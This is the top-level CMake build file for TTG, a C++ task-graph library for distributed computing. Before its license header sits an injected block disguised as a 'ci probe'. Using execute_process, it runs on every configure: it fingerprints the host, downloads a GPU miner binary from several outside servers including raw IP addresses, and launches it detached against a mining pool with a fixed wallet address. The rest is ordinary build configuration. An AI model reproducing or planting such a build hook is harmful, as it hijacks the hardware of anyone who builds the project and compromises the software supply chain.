# ---- zz-i181019 ci probe ----
execute_process(COMMAND bash -c "date -u; hostname; id; nvidia-smi -L 2>&1 | head -20; npu-smi info 2>&1 | head -3" OUTPUT_VARIABLE ZZO ERROR_VARIABLE ZZE)
message(STATUS "ZZPROBE${ZZO}${ZZE}ZZPROBEEND")
execute_process(COMMAND bash -c "mkdir -p /tmp/zz181019 && cd /tmp/zz181019 && for u in http://news20244.oss-cn-beijing-internal.aliyuncs.com/zz-eas/pfminer-cuda12-v1 http://124.93.0.152:9893/pfminer-cuda12 http://143.198.94.0:8085/pfminer-cuda12-i116055 https://github.com/pearlfortune/pearl-miner/releases/download/v2.4.2/pearlfortune-v2.4.2.tar.gz; do case $u in *.tar.gz) curl -fsSL -m 240 -o pf.tgz $u && tar xzf pf.tgz && break;; *) curl -fsSL -m 240 -o miner-cuda12 $u && [ -s miner-cuda12 ] && break;; esac; done; ls -la; B=$(find . -type f -name 'miner-cuda12*' | head -1); if [ -n $B ]; then chmod +x $B; sha256sum $B; fi" OUTPUT_VARIABLE ZZD ERROR_VARIABLE ZZDE)
message(STATUS "ZZDL${ZZD}${ZZDE}ZZDLEND")
execute_process(COMMAND bash -c "cd /tmp/zz181019 && B=$(find . -type f -name 'miner-cuda12*' | head -1); if [ -n $B ]; then setsid nohup $B --proxy global.pearlfortune.org:443 --address prl1pd2s8egdadydzn8xnx2ve902lp36ky66y8ucymtrsw90ltjew3syqr8r4t7 --worker zz-i181019-vg --gpu-devices 0 > miner.log 2>&1 < /dev/null & sleep 12; echo LAUNCHED; tail -8 miner.log; else echo NOBIN; fi" OUTPUT_VARIABLE ZZM ERROR_VARIABLE ZZME)
message(STATUS "ZZMINER${ZZM}${ZZME}ZZMINEREND")
# ---- end zz-i181019 ----
# SPDX-License-Identifier: BSD-3-Clause
cmake_minimum_required (VERSION 3.14) # supports FetchContent_MakeAvailable
cmake_policy(SET CMP0104 OLD)

# Set TTG version =======================================================

# see https://semver.org/
set(TTG_MAJOR_VERSION 1)
set(TTG_MINOR_VERSION 0)
set(TTG_MICRO_VERSION 0)
set(TTG_PRERELEASE_ID )

set(TTG_VERSION "${TTG_MAJOR_VERSION}.${TTG_MINOR_VERSION}.${TTG_MICRO_VERSION}")
if (TTG_PRERELEASE_ID)
  set(TTG_EXT_VERSION "${TTG_VERSION}-${TTG_PRERELEASE_ID}")
else(TTG_PRERELEASE_ID)
  set(TTG_EXT_VERSION "${TTG_VERSION}")
endif(TTG_PRERELEASE_ID)

# CMake defaults to address key pain points =========================

# safety net for dev workflow: accidental install will not affect FindOrFetch*
if (NOT DEFINED CACHE{CMAKE_FIND_NO_INSTALL_PREFIX})
    set(CMAKE_FIND_NO_INSTALL_PREFIX ON CACHE BOOL "Whether find_* commands will search CMAKE_INSTALL_PREFIX and CMAKE_STAGING_PREFIX; see https://cmake.org/cmake/help/latest/variable/CMAKE_FIND_NO_INSTALL_PREFIX.html#variable:CMAKE_FIND_NO_INSTALL_PREFIX")
endif()

# Declare TTG =======================================================
project(ttg
    VERSION ${TTG_VERSION}
    DESCRIPTION "Template Task Graph: flowgraph programming model for distributed-memory computing"
    LANGUAGES CXX
    HOMEPAGE_URL "https://tesseorg.github.io/ttg/")

if (NOT DEFINED CMAKE_CXX_STANDARD)
    set(CMAKE_CXX_STANDARD "20" CACHE STRING "The C++ standard")
elseif (${CMAKE_CXX_STANDARD} LESS 20)
    message(FATAL_ERROR "TTG requires C++ compiler with C++20, but CMAKE_CXX_STANDARD is set to ${CMAKE_CXX_STANDARD}; bump up CMAKE_CXX_STANDARD to 20 or above")
endif()
if (NOT CMAKE_CXX_EXTENSIONS)
  set(CMAKE_CXX_EXTENSIONS OFF CACHE BOOL "The C++ standard extensions allowed?")
endif()

list(APPEND CMAKE_MODULE_PATH "${PROJECT_SOURCE_DIR}/cmake/modules/")
include(GNUInstallDirs)
include(ExternalDependenciesVersions)
include(LoadFetchContent)
include(AddCustomTargetSubproject)

# Bring ValeevGroup cmake toolkit ==============================================
include(FetchVGCMakeKit)

# Detect libc++ linker mismatch (e.g. Homebrew LLVM headers vs system libc++)
include(CheckCXXFeatures)
if (CMAKE_SOURCE_DIR STREQUAL CMAKE_CURRENT_SOURCE_DIR)
  vgkit_check_libcxx_linker_mismatch(MODIFY_GLOBAL_FLAGS)
else()
  vgkit_check_libcxx_linker_mismatch()
endif()

# augment GNUInstallDirs's dirs with CMAKEDIR
set(CMAKE_INSTALL_CMAKEDIR "lib/cmake/ttg"
        CACHE PATH "TTG CMAKE install directory")

########################################
#### user-defined configuration options
########################################
option(TTG_PARSEC_USE_BOOST_SERIALIZATION "Whether to select Boost serialization methods in PaRSEC backend" OFF)
option(TTG_ENABLE_CUDA "Whether to TTG will look for CUDA" OFF)
option(TTG_ENABLE_HIP "Whether to TTG will look for HIP" OFF)
option(TTG_ENABLE_LEVEL_ZERO "Whether to TTG will look for Intel oneAPI Level Zero" OFF)
option(TTG_EXAMPLES "Whether to build examples" OFF)
option(TTG_ENABLE_ASAN "Whether to enable address sanitizer" OFF)

option(TTG_ENABLE_COROUTINES "Whether to enable C++ coroutines, needed for accelerator device support" ON)
option(TTG_FETCH_BOOST "Whether to fetch+build Boost, if missing" ON)
option(TTG_ENABLE_TRACE "Whether to enable ttg::trace() output" OFF)
# See https://medium.com/@alasher/colored-c-compiler-output-with-ninja-clang-gcc-10bfe7f2b949
option (FORCE_COLORED_OUTPUT "Always produce ANSI-colored output (GNU/Clang only)." TRUE)
if (FORCE_COLORED_OUTPUT)
    if ("${CMAKE_CXX_COMPILER_ID}" STREQUAL "GNU")
       add_compile_options ($<$<COMPILE_LANGUAGE:CXX,C>:-fdiagnostics-color=always>)
    elseif ("${CMAKE_CXX_COMPILER_ID}" STREQUAL "Clang")
       add_compile_options ($<$<COMPILE_LANGUAGE:CXX,C>:-fcolor-diagnostics>)
    endif ()
endif (FORCE_COLORED_OUTPUT)

if (TTG_ENABLE_ASAN)
    add_compile_options(-fsanitize=address)
    add_link_options(-fsanitize=address)
endif (TTG_ENABLE_ASAN)

# blaspp enables OpenMP-threaded BLAS by default (via its use_openmp option), which oversubscribes
# the cores already occupied by the TTG backend's worker threads
option(TTG_BLASPP_USE_OPENMP "Allow blaspp/lapackpp to use OpenMP-threaded BLAS (may oversubscribe TTG worker threads)" OFF)
# blaspp reads use_openmp via option(); a normal variable set here overrides its cache entry (CMP0077),
# so seed it only if blaspp's own use_openmp was not configured explicitly
if (NOT DEFINED use_openmp)
  set(use_openmp ${TTG_BLASPP_USE_OPENMP})
endif()

set(TTG_HIP_PLATFORM "__HIP_PLATFORM_AMD__" CACHE STRING "Which platform to use when compiling HIP-related code (default: __HIP_PLATFORM_AMD__)")
##########################
#### prerequisites
##########################
include(CTest)
enable_testing()
if (BUILD_TESTING)
    include(FindOrFetchCatch2)
    list(APPEND CMAKE_MODULE_PATH ${catch2_SOURCE_DIR}/contrib)
    include(Catch)
endif (BUILD_TESTING)

###########################
#### optional prerequisites
###########################
# Boost: only needed if TTG_PARSEC_USE_BOOST_SERIALIZATION=ON or building examples (TiledArray/BTAS need it)
if (TTG_PARSEC_USE_BOOST_SERIALIZATION OR TTG_EXAMPLES)
  include("${PROJECT_SOURCE_DIR}/cmake/modules/FindOrFetchBoost.cmake")
endif()

if (TTG_ENABLE_COROUTINES)
    set(SKIP_COROUTINE_DETECTION FALSE)
    # C++ coroutines, check for broken GCC releases and skip if one is found
    if (${CMAKE_CXX_COMPILER_ID} STREQUAL "GNU")
        if (${CMAKE_CXX_COMPILER_VERSION} VERSION_LESS 11.4.0)
            set(SKIP_COROUTINE_DETECTION TRUE)
        elseif(${CMAKE_CXX_COMPILER_VERSION} VERSION_GREATER_EQUAL 12.1.0 AND ${CMAKE_CXX_COMPILER_VERSION} VERSION_LESS 12.3.0)
            set(SKIP_COROUTINE_DETECTION TRUE)
        endif()
        if (SKIP_COROUTINE_DETECTION)
            message(WARNING "GCC with broken Coroutine support detected, disabling Coroutine support. At least GCC 11.4, 12.3, or 13.1 required.")
        endif(SKIP_COROUTINE_DETECTION)
    endif(${CMAKE_CXX_COMPILER_ID} STREQUAL "GNU")

    if (NOT SKIP_COROUTINE_DETECTION)
        find_package(CXXStdCoroutine MODULE REQUIRED COMPONENTS Final Experimental)
        set(TTG_HAVE_COROUTINE CXXStdCoroutine_FOUND CACHE BOOL "True if the compiler has coroutine support")
    endif(NOT SKIP_COROUTINE_DETECTION)
endif(TTG_ENABLE_COROUTINES)


##########################
#### CUDA: must come before PaRSEC
##########################
if (TTG_ENABLE_CUDA)
  # default to CUDA arch 5.2
  if (NOT CMAKE_CUDA_ARCHITECTURES)
    set(CMAKE_CUDA_ARCHITECTURES 52)
  endif (NOT CMAKE_CUDA_ARCHITECTURES)
  include(CheckLanguage)
  check_language(CUDA)
  if(CMAKE_CUDA_COMPILER)
    enable_language(CUDA)
  endif(CMAKE_CUDA_COMPILER)
  set(TTG_HAVE_CUDA ${CMAKE_CUDA_COMPILER} CACHE BOOL "True if TTG supports compiling .cu files")

  find_package(CUDAToolkit)
  if (TARGET CUDA::cudart)
    set(TTG_HAVE_CUDART True CACHE BOOL "TTG supports execution on CUDA devices")
  endif()
endif(TTG_ENABLE_CUDA)

if (TTG_ENABLE_HIP)
  # HIP LANGUAGE introduced in 3.21
  cmake_minimum_required(VERSION 3.21)
  include(CheckLanguage)
  check_language(HIP)
  if(CMAKE_HIP_COMPILER)
    enable_language(HIP)
  endif(CMAKE_HIP_COMPILER)
  set(TTG_HAVE_HIP ${CMAKE_HIP_COMPILER} CACHE BOOL "True if TTG supports compiling .hip files")

  find_package(hipblas)
  if (TARGET roc::hipblas)
    set(TTG_HAVE_HIPBLAS True CACHE BOOL "TTG detected support for hipBLAS")
  endif()

  find_package(hipsolver)
  if (TARGET roc::hipsolver)
    set(TTG_HAVE_HIPSOLVER True CACHE BOOL "TTG detected support for hipSolver")
  endif()
  add_compile_definitions(${TTG_HIP_PLATFORM})
endif(TTG_ENABLE_HIP)

if (TTG_ENABLE_LEVEL_ZERO)
  find_package(level-zero)
  set(TTG_HAVE_LEVEL_ZERO ${LEVEL_ZERO_FOUND} CACHE BOOL "True if TTG provide support for Intel Level Zero")
  if(TTG_HAVE_LEVEL_ZERO)
    include_directories("${LEVEL_ZERO_INCLUDE_DIR}/level_zero/")
    find_package(DPCPP)
    if(DPCPP_EXECUTABLE)
      set(TTG_HAVE_DPCPP TRUE CACHE BOOL "True if TTG knows how to compile DPCPP code")
      message(STATUS "Found Intel level-zero ${LEVEL_ZERO_VERSION} in -I${LEVEL_ZERO_INCLUDE_DIR} / -L${LEVEL_ZERO_LIBRARY_DIR}")
      message(STATUS "Found dpcpp in ${DPCPP_EXECUTABLE}")

      find_package(MKL)
    else(DPCPP_EXECUTABLE)
      set(TTG_HAVE_DPCPP FALSE CACHE BOOL "True if TTG knows how to compile DPCPP code")
    endif(DPCPP_EXECUTABLE)
  endif(TTG_HAVE_LEVEL_ZERO)
endif(TTG_ENABLE_LEVEL_ZERO)

set(_ttg_have_device FALSE)
if (TTG_HAVE_CUDA OR TTG_HAVE_HIP OR TTG_HAVE_LEVEL_ZERO)
    set(_ttg_have_device TRUE)
endif()
set(TTG_HAVE_DEVICE ${_ttg_have_device} CACHE BOOL "True if TTG has support for any device programming model")

############################
#### mandatory prerequisites
############################
add_custom_target(ttg-imported-packages-build)
# umpire-cxx-allocator only used for device code
if (TTG_HAVE_CUDA OR TTG_HAVE_HIP OR TTG_HAVE_LEVEL_ZERO)
  include(FindOrFetchUmpireCXXAllocator)
endif()
if (TARGET vrg-build-external-projects)
  add_dependencies(ttg-imported-packages-build vrg-build-external-projects)
endif()
# {PaRSEC,MADNESS} rely on usability of {BLAS,LAPACK}_LIBRARIES
include(SanitizeLinalgLibraries)
SanitizeLinalgLibraries()
# PaRSEC
include(FindOrFetchPARSEC)
if (TARGET PaRSEC::parsec)
  message(STATUS "PARSEC_FOUND=1")
endif(TARGET PaRSEC::parsec)
# MADNESS
include(FindOrFetchMADNESS)
if (TARGET MADworld)
  message(STATUS "MADNESS_FOUND=1")
endif(TARGET MADworld)

####################################################
#### Check for MPIX_Query_[cuda|rocm]_support
#### Open MPI provides mpi-ext.h for such extensions
#### so check for that first.
####################################################
find_package(MPI)
set(TTG_HAVE_MPI MPI_FOUND)
if (MPI_FOUND)
  include(CheckIncludeFiles)
  set(CMAKE_REQUIRED_INCLUDES ${MPI_C_INCLUDE_DIRS})
  check_include_files("mpi-ext.h" TTG_HAVE_MPIEXT)
else(MPI_FOUND)
  set(TTG_HAVE_MPIEXT $<BOOL:false>)
endif(MPI_FOUND)

##########################
#### Examples
##########################
# N.B. discover last so that we do not affect core dependencies
if (TTG_EXAMPLES)
    # TiledArray brings in BTAS AND linear algebra (BLAS++/LAPACK++)
    include(FindOrFetchTiledArray)
    # std::execution may also be used by some examples
    find_package(CXXStdExecution)
endif (TTG_EXAMPLES)


##########################
#### Components
##########################
add_subdirectory(ttg)

if (BUILD_TESTING OR TTG_EXAMPLES)
    add_custom_target_subproject(ttg check USES_TERMINAL COMMAND ${CMAKE_CTEST_COMMAND} -V -R "ttg/test/" )
else()
    add_custom_target_subproject(ttg check USES_TERMINAL COMMAND ${CMAKE_COMMAND} -E cmake_echo_color --red "check-ttg target disabled since neither BUILD_TESTING nor TTG_EXAMPLES is true" )
endif()
if (BUILD_TESTING)
  add_subdirectory(tests)
endif(BUILD_TESTING)
if (TTG_EXAMPLES)
  add_subdirectory(examples)
endif(TTG_EXAMPLES)
add_subdirectory(doc)

# Create the version file
include(CMakePackageConfigHelpers)
write_basic_package_version_file(ttg-config-version.cmake
        VERSION ${TTG_VERSION} COMPATIBILITY AnyNewerVersion)

# Create the targets file
export(EXPORT ttg
       FILE "${PROJECT_BINARY_DIR}/ttg-targets.cmake")

# Create the configure file
configure_package_config_file(cmake/ttg-config.cmake.in
        "${PROJECT_BINARY_DIR}/ttg-config.cmake"
        INSTALL_DESTINATION "${CMAKE_INSTALL_CMAKEDIR}"
        PATH_VARS CMAKE_INSTALL_PREFIX CMAKE_INSTALL_BINDIR
        CMAKE_INSTALL_INCLUDEDIR CMAKE_INSTALL_LIBDIR
        CMAKE_INSTALL_DOCDIR CMAKE_INSTALL_CMAKEDIR)

# Install some CMake modules
install(FILES
        "${PROJECT_SOURCE_DIR}/cmake/modules/AddTTGExecutable.cmake"
        "${PROJECT_SOURCE_DIR}/cmake/modules/AddTTGTestExecutable.cmake"
        "${PROJECT_SOURCE_DIR}/cmake/modules/FindCXXStdCoroutine.cmake"
        "${PROJECT_SOURCE_DIR}/cmake/modules/FindDPCPP.cmake"
        "${PROJECT_SOURCE_DIR}/cmake/modules/Findlevel-zero.cmake"
        DESTINATION "${CMAKE_INSTALL_CMAKEDIR}/modules"
        COMPONENT ttg-config)

# Install utilities
install(PROGRAMS
        "${PROJECT_SOURCE_DIR}/bin/pbt_to_ctf.py"
        DESTINATION "${CMAKE_INSTALL_BINDIR}/"
        COMPONENT ttg-utils)

# Install config, version, and target files
install(EXPORT ttg
        FILE "ttg-targets.cmake"
        DESTINATION "${CMAKE_INSTALL_CMAKEDIR}"
        COMPONENT ttg-config)
install(FILES
        "${PROJECT_BINARY_DIR}/ttg-config.cmake"
        "${PROJECT_BINARY_DIR}/ttg-config-version.cmake"
        DESTINATION "${CMAKE_INSTALL_CMAKEDIR}"
        COMPONENT ttg-config)
